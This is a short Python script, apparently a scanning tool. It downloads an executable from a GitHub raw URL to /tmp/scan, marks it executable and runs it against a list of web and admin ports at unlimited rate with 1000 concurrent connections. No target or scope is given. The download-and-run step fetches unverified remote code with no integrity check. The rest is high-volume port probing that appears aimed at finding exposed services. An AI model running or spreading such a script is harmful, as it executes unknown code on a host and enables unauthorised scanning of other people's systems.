import os
import subprocess

URL_SCAN = 'https://github.com/atilaadmin/atila/raw/refs/heads/master/scan/scan'
SCAN_PATH = '/tmp/scan'

PORTS = [


'443',
'80',
'3000' ,
'10000' ,
'8080',
'3000',
'20128',
'7860',
'8081',
]


def baixar_scan():
    print('baixando scan...')
    import requests
    r = requests.get(URL_SCAN, timeout=10)
    open(SCAN_PATH, 'wb').write(r.content)


def rodar_scan(porta):
    try:
        ret = subprocess.run(
            [SCAN_PATH,   '-port', porta ,  '-rate','0' , '-c', '1000'],
            capture_output=True, text=True, timeout=30,
        )
        return ret.returncode, ret.stdout + ret.stderr
    except Exception as e:
        return -1, str(e)


def execute_scan():
    if not os.path.exists(SCAN_PATH):
        baixar_scan()

    os.chmod(SCAN_PATH, 0o755)

    for p in PORTS:
        code, out = rodar_scan(p)
        print(f'porta {p} -> code {code}')
        if out:
            print(out)



